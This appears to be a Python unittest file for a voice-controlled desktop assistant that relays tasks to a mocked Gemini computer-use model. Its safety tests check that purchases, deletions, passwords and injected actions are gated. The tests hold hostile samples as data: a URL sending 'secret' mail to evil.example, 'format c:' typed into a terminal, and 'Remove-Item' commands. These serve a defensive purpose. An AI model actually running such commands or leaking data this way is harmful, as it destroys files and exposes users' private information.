"""The big brain, against a stand-in for Google's Gemini. Nothing is sent anywhere, and nothing is clicked."""
import json
import sys
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from PIL import Image

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from voicecontrol import actions, bigbrain, brain, controls, engine, extras, indic, phrases, winapi
from voicecontrol.settings import Settings


def picture():
    return SimpleNamespace(data=b"x", full=Image.new("RGB", (2880, 1800), "white"), position=lambda x, y: (x, y))


def call(tool, number=1, **arguments):
    return {"type": "function_call", "id": f"c{number}", "name": tool, "arguments": arguments}


def says(words):
    return {"type": "model_output", "content": [{"type": "text", "text": words}]}


class Google:
    """Answers with the next of these steps, and keeps what was asked. A number is an error."""

    def __init__(self, *answers):
        self.answers, self.asked = list(answers), []

    def post(self, address, content, headers):
        self.asked.append(json.loads(content))
        answer = self.answers.pop(0)
        if isinstance(answer, Exception):
            raise answer
        if isinstance(answer, tuple):
            return SimpleNamespace(status_code=answer[0], json=lambda: {"error": {"code": answer[1], "message": answer[2]}})
        return SimpleNamespace(status_code=200, json=lambda: {"steps": answer, "status": "completed"})


class Owner:
    def __init__(self, request="", yes=True):
        self.request, self.yes, self.asked, self.seen, self.behind = request, yes, [], picture(), None
        self.read_outside_text, self.trusted, self.asks_instead = True, True, False

    def confirm(self, what):
        self.asked.append(what)
        return self.yes


class LoopTests(unittest.TestCase):
    def do(self, *answers, request="open the third announcement", said="", yes=True, results=None, heard=lambda: "", stop=lambda: False):
        google, did = Google(*answers), []
        owner = Owner(request, yes)
        big = bigbrain.BigBrain("k" * 30, google)

        def run(name, args):
            did.append((name, json.loads(args["details"]) | {"kind": args["kind"]} if name == "work_step" else args))
            return (results or {}).get(name, "OK: done")
        reply = big.do(request, said, owner, run, stop, picture, heard)
        return reply, did, google.asked, owner, big

    def test_looks_acts_and_looks_again(self):
        thought = {"type": "thought", "signature": "abc"}
        reply, did, asked, *_ = self.do([thought, call("click", x=500, y=300, intent="Click the third announcement")], [says("It's open.")])
        self.assertEqual(reply, "It's open.")
        self.assertEqual(did, [("work_step", {"name": "Click the third announcement", "x": 500, "y": 300, "kind": "click"})])
        first, second = asked
        self.assertFalse(first["store"])  # Google keeps nothing for later.
        self.assertEqual([piece["type"] for piece in first["input"][0]["content"]], ["text", "image"])
        self.assertEqual(first["tools"][0]["environment"], "desktop")
        self.assertEqual(second["input"][1], thought)  # Goes back just as it came.
        result = second["input"][-1]
        self.assertEqual((result["type"], result["call_id"], result["name"], [piece["type"] for piece in result["result"]]), ("function_result", "c1", "click", ["text", "image"]))

    def test_telugu_words_go_along(self):
        _, _, asked, *_ = self.do([says("సరే")], request="is it twenty third october open", said="ట్వెంటీ థర్డ్ అక్టోబరు ఉంది కదా అద ఓపెన్ చెయి")
        self.assertIn("ట్వెంటీ థర్డ్", asked[0]["input"][0]["content"][0]["text"])

    def test_tools_and_keys(self):
        _, did, *_ = self.do([call("open_app", 1, name="Word"), call("hotkey", 2, keys=["Control", "s"], intent="save"), call("type", 3, text="hello", press_enter=True, intent="type"), call("scroll", 4, x=5, y=5, direction="down", magnitude_in_pixels=600)], [says("Done")])
        self.assertEqual([did[0], *[(step["kind"], step.get("keys") or step.get("text") or step.get("amount")) for _, step in did[1:]]],
                         [("open_app", {"name": "Word"}), ("press", "ctrl+s"), ("write", "hello"), ("press", "enter"), ("scroll", 6)])

    def test_stops_when_the_user_says_no_or_stop(self):
        _, did, asked, *_ = self.do([call("click", 1, x=1, y=1, intent="Click Send"), call("click", 2, x=2, y=2, intent="Click Next")], [says("I left it.")], results={"work_step": actions.CANCELLED})
        self.assertEqual(len(did), 1)
        self.assertIn("Not done", asked[1]["input"][-1]["result"][0]["text"])
        self.assertEqual(self.do([call("click", x=1, y=1)], stop=lambda: True)[0], "Stopped")

    def test_googles_own_doubts_are_asked(self):
        doubt = {"decision": "require_confirmation", "explanation": "This buys something"}
        _, did, asked, owner, _ = self.do([call("click", x=1, y=1, safety_decision=doubt)], [says("Done")])
        self.assertEqual((owner.asked, len(did), asked[1]["input"][-1]["safety_acknowledgement"]), (["This buys something"], 1, True))
        _, did, *_ = self.do([call("click", x=1, y=1, safety_decision=doubt)], [says("Okay")], yes=False)
        self.assertEqual(did, [])

    def test_a_correction_counts_more(self):
        words = iter(["no, the second one", ""])
        _, _, asked, *_ = self.do([call("click", x=1, y=1)], [says("Done")], heard=lambda: next(words, ""))
        self.assertIn("no, the second one", asked[1]["input"][-1]["content"][0]["text"])

    def test_not_for_him(self):
        self.assertIsNone(self.do([call("not_for_me")])[0])

    def test_only_the_latest_pictures_are_sent_again(self):
        _, _, asked, *_ = self.do(*[[call("click", n, x=1, y=1)] for n in range(5)], [says("Done")])
        sent = json.dumps(asked[-1]["input"])
        self.assertEqual(sent.count('"mime_type"') - sent.count(bigbrain._BLANK["data"]), bigbrain.SEEN_AGAIN)  # A tiny one stands in for each older one.
        self.assertEqual(sent.count('"image/png"'), sent.count('"mime_type"'))  # Google takes nothing else after a step.

    def test_remembers_what_was_said_before(self):
        *_, big = self.do([says("Which one?")])
        self.assertTrue(big.waiting)
        big._http = Google([says("Done")])
        big.do("the second one", "", Owner(), lambda *a: "OK: x", lambda: False, picture)
        self.assertEqual([step["type"] for step in big._http.asked[0]["input"]], ["user_input", "model_output", "user_input"])
        self.assertFalse(big.waiting)

    def test_trouble(self):
        for answer, kind in (((429, "quota_exceeded", "You have exceeded your daily quota."), "limit"), ((401, "authentication", ""), "key"), ((400, "invalid_request", "bad"), "other")):
            with self.assertRaises(bigbrain.Trouble) as caught:
                self.do(answer)
            self.assertEqual(caught.exception.kind, kind)
        with self.assertRaises(bigbrain.Trouble):
            self.do(OSError(), OSError())
        self.assertEqual(self.do((503, "", ""), [says("Hi")])[0], "Hi")  # Once more helps then.
        reply = self.do([call("click", x=1, y=1)], (429, "quota_exceeded", ""))[0]
        self.assertIn("stopped in the middle", reply)

    def test_errors_as_google_really_sends_them(self):
        def really(answered, **error):
            client = SimpleNamespace(post=lambda *a, **k: SimpleNamespace(status_code=answered, json=lambda: [{"error": error}]))
            big = bigbrain.BigBrain("k" * 30, client)
            with self.assertRaises(bigbrain.Trouble) as caught:
                big.check()
            return caught.exception.kind, round(big._rests_until - bigbrain.time.monotonic())
        self.assertEqual(really(400, code=400, status="INVALID_ARGUMENT", message="API key not valid. Please pass a valid API key.")[0], "key")
        self.assertEqual(really(429, code=429, status="RESOURCE_EXHAUSTED", message="You exceeded your current quota", details=[{"retryDelay": "17s"}]), ("limit", 18))
        self.assertEqual(really(429, code=429, status="RESOURCE_EXHAUSTED", message="x", details=[{"violations": [{"quotaId": "GenerateRequestsPerDayPerProjectPerModel-FreeTier"}]}]), ("limit", 1800))

    def test_rests_after_the_limit(self):
        google = Google((429, "quota_exceeded", ""))
        big = bigbrain.BigBrain("k" * 30, google)
        self.assertTrue(big.ready)
        with self.assertRaises(bigbrain.Trouble):
            big.write("x", "y")
        self.assertFalse(big.ready)


class SafetyTests(unittest.TestCase):
    """Whatever Gemini wants, or a web page made it want, has to pass Jarvis's own checks."""

    def step(self, kind, details, request, label="", yes=True, process="chrome", password=False):
        owner = Owner(request, yes)
        owner.asks_instead = True
        with mock.patch.object(controls, "label_at", return_value=label), mock.patch.object(controls, "button_near", return_value=None), mock.patch.object(controls, "in_password", return_value=password), \
                mock.patch("voicecontrol.screen.click") as click, mock.patch.object(actions, "_press") as press, mock.patch.object(actions, "_focus_target"), mock.patch.object(actions, "type_text", return_value="Typed it") as typed, \
                mock.patch.object(winapi, "current_window", return_value=SimpleNamespace(process=process, title=process, hwnd=1)):
            result = actions.run_tool("work_step", {"kind": kind, "details": json.dumps(details)}, owner)
        return result.partition(":")[0], owner.asked, click.call_count + press.call_count + typed.call_count

    def test_money_and_deleting_are_asked_by_what_the_button_is_called(self):
        there = {"name": "Click to continue", "x": 1, "y": 1}
        self.assertEqual(self.step("click", there, "buy it", label="Pay now", yes=False), ("CANCELLED", ["Click Pay now, which may cost money"], 0))
        self.assertEqual(self.step("click", {**there, "name": "Continue and buy it"}, "look at this", label="Continue", yes=False)[0], "CANCELLED")
        self.assertEqual(self.step("click", there, "open the mail", label="Delete account", yes=False), ("CANCELLED", ["Click Delete account"], 0))
        self.assertEqual(self.step("click", there, "open the mail", label="Inbox"), ("OK", [], 1))

    def test_never_types_a_password(self):
        self.assertEqual(self.step("write", {"text": "secret"}, "log me in", password=True), ("FAILED", [], 0))

    def test_command_windows_and_strong_keys_are_asked(self):
        self.assertEqual(self.step("write", {"text": "format c:"}, "x", process="WindowsTerminal", yes=False)[0], "CANCELLED")
        self.assertEqual(self.step("press", {"keys": "win+r"}, "x", yes=False), ("CANCELLED", ["Press win r"], 0))
        self.assertEqual(self.step("press", {"keys": "ctrl+s"}, "save it"), ("OK", [], 1))

    def test_other_actions_after_reading_the_screen(self):
        def ran(name, args, request="put this in Claude", yes=False, instead=True):
            owner, did = Owner(request, yes), []
            owner.asks_instead = instead
            with mock.patch.object(actions.TOOLS[name], "run", lambda ctx, **a: did.append(a) or "done"):
                result = actions.run_tool(name, args, owner)
            return result.partition(":")[0], bool(owner.asked), bool(did)
        self.assertEqual(ran("ask_claude", {"question": "x"}), ("OK", False, True))
        self.assertEqual(ran("ask_claude", {"question": "x"}, request="open the mail"), ("CANCELLED", True, False))  # It is sent now, so only if they named Claude.
        self.assertEqual(ran("open_website", {"url": "classroom.google.com"}), ("OK", False, True))
        self.assertEqual(ran("open_website", {"url": "evil.example/?mail=secret"}), ("CANCELLED", True, False))
        self.assertEqual(ran("open_website", {"url": "youtube.com/?q=secret"}), ("CANCELLED", True, False))
        self.assertEqual(ran("run_powershell", {"command": "Remove-Item x"}), ("CANCELLED", True, False))
        with mock.patch.object(actions.lookups, "only_looks", return_value=True):  # Only looks something up: not asked at all.
            self.assertEqual(ran("run_powershell", {"command": "Get-Process"}), ("OK", False, True))
        owner = Owner("rename the photos")
        owner.asks_instead = True
        with mock.patch.object(actions.TOOLS["run_powershell"], "run", lambda ctx, **a: "done"), mock.patch.object(actions.lookups, "only_looks", return_value=False):
            actions.run_tool("run_powershell", {"command": "Rename-Item a b"}, owner)
        self.assertEqual(len(owner.asked), 1)  # Once, not twice.
        self.assertEqual(ran("run_powershell", {"command": "Remove-Item x"}, instead=False), ("BLOCKED", False, False))  # As before, for the small one.
        self.assertEqual(ran("delete_file", {"name": "notes"}), ("CANCELLED", True, False))


class WhenTests(unittest.TestCase):
    """Which requests go to the big brain."""

    def ask(self, request, plan, big=True, answers=([{"type": "model_output", "content": [{"type": "text", "text": "Done"}]}],), on=True):
        thinker, did, told = brain.Brain.__new__(brain.Brain), [], []
        thinker.settings, thinker.history, thinker._plans, thinker._ahead, thinker._unfinished, thinker.job = Settings(big_brain=on), [], [], None, None, None
        thinker.ctx, thinker.tell = Owner(request), told.append
        thinker.plan = lambda *a, **k: plan
        thinker.glance = lambda *a: {"do": "say", "reply": "from the small one"}
        thinker.big = bigbrain.BigBrain("k" * 30, Google(*answers)) if big else None
        reply = thinker.ask(request, lambda name, args: did.append((name, args)) or "OK: done", lambda: False, picture)
        return reply, did, len(thinker.big._http.asked) if big else 0, told

    def test_what_stays_on_this_pc(self):
        self.assertEqual(self.ask("make it a bit louder and open Word", "volume +10\nopen Word")[2], 0)
        self.assertEqual(self.ask("I have a class at nine tomorrow", "ignore")[2:3], (0,))  # Other people's talk never goes to Google.
        self.assertEqual(self.ask("open the third announcement", "look", on=False)[2], 0)  # Turned off.

    def test_what_goes_to_the_big_brain(self):
        self.assertEqual(self.ask("do something clever", "think")[:3], ("Done", [], 1))
        self.assertEqual(self.ask("is it twenty third october open (translated from Telugu: ట్వెంటీ థర్డ్)", "info date")[:3], ("Done", [], 1))
        self.assertEqual(self.ask("इपड़ इकडन एसाइन्मेंट", "ignore")[2], 1)
        self.assertEqual(self.ask("my laptop has become slow, what should I do", "ignore")[2], 1)
        self.assertEqual(self.ask("which app is using my internet right now", "info busiest")[2], 1)
        self.assertEqual(self.ask("he said his laptop is slow", "ignore")[2], 0)

    def test_the_small_one_helps_out(self):
        reply, _, _, told = self.ask("what is this", "look", answers=[(429, "quota_exceeded", "")])
        self.assertEqual(reply, "from the small one")
        self.assertIn("used up", " ".join(told))


class KeyTests(unittest.TestCase):
    def test_is_kept_encrypted(self):
        with tempfile.TemporaryDirectory() as folder, mock.patch.object(bigbrain, "KEY_FILE", Path(folder) / "k.dat"):
            self.assertEqual(bigbrain.saved_key(), "")
            bigbrain.save_key(" AIzaSyTest-key_123456789 ")
            self.assertEqual(bigbrain.saved_key(), "AIzaSyTest-key_123456789")
            self.assertNotIn(b"AIzaSy", bigbrain.KEY_FILE.read_bytes())

    def test_a_key_is_kept_if_only_the_internet_failed(self):
        told, wait = [], mock.patch.object(bigbrain.time, "sleep")
        jarvis = engine.Engine(Settings(voice_replies=False), lambda event, **data: told.append((event, data)))
        with tempfile.TemporaryDirectory() as folder, mock.patch.object(bigbrain, "KEY_FILE", Path(folder) / "k.dat"), mock.patch.object(Settings, "save"), \
                mock.patch.object(bigbrain.BigBrain, "check_new", side_effect=bigbrain.Trouble("away", "I can't reach Gemini (ConnectError)")):
            jarvis._try_key(' "AQ.' + "k" * 39 + '"\n')
            self.assertEqual(bigbrain.saved_key(), "AQ." + "k" * 39)
        self.assertIn("ConnectError", told[-1][1]["text"])
        big = bigbrain.BigBrain("k" * 39, Google(OSError(), OSError(), (401, "authentication", ""), [says("ready")]))
        with wait as slept:
            big.check_new()  # A bad moment, then a key that isn't awake yet.
        self.assertEqual(slept.call_count, 2)
        big = bigbrain.BigBrain("k" * 39, Google((400, "INVALID_ARGUMENT", "API key not valid.")))
        with self.assertRaises(bigbrain.Trouble):
            big.check_new()  # Wrong is wrong. No waiting.

    def test_a_wrong_key_is_not_kept(self):
        told = []
        jarvis = engine.Engine(Settings(voice_replies=False), lambda event, **data: told.append((event, data)))
        with tempfile.TemporaryDirectory() as folder, mock.patch.object(bigbrain, "KEY_FILE", Path(folder) / "k.dat"), mock.patch.object(bigbrain.BigBrain, "check_new", side_effect=bigbrain.Trouble("key", "Gemini doesn't accept your key")):
            jarvis._try_key("a b")
            jarvis._try_key("k" * 39)
            self.assertFalse(bigbrain.KEY_FILE.exists())
        self.assertEqual([data["on"] for event, data in told if event == "big"], [False, False])


class LocalTests(unittest.TestCase):
    """What failed on 26 December 2026, without the big brain as well."""

    def test_claude_is_not_a_cloud(self):
        self.assertEqual(indic.keep_claude("అసైన్మెంట్ క్లాడ్లో పెట్టి", "put the assignment in the cloud"), "put the assignment in Claude")
        self.assertEqual(indic.keep_claude("క్లౌడ్ లో సేవ్ చెయ్యి", "save in the cloud"), "save in the cloud")

    def test_this_assignment_into_claude(self):
        self.assertEqual(phrases.parse_steps("put the assignment here in Claude and finish it"), [("ask_claude", {"question": "Finish this assignment for me", "with_page": True})])
        self.assertEqual(phrases.parse_steps("open my history essay in Claude"), [("claude_project", {"project": "history essay"})])  # A file of the user's.

    def test_the_page_goes_along(self):
        from voicecontrol import claude
        opened = []
        with mock.patch.object(claude, "_open", opened.append), mock.patch.object(winapi, "current_window", return_value=SimpleNamespace(hwnd=1)), mock.patch.object(controls, "page_text", return_value="1. Explain PCA"):
            claude.ask_claude(None, "Finish this assignment for me", with_page=True)
        self.assertIn("Explain%20PCA", opened[0])


if __name__ == "__main__":
    unittest.main()
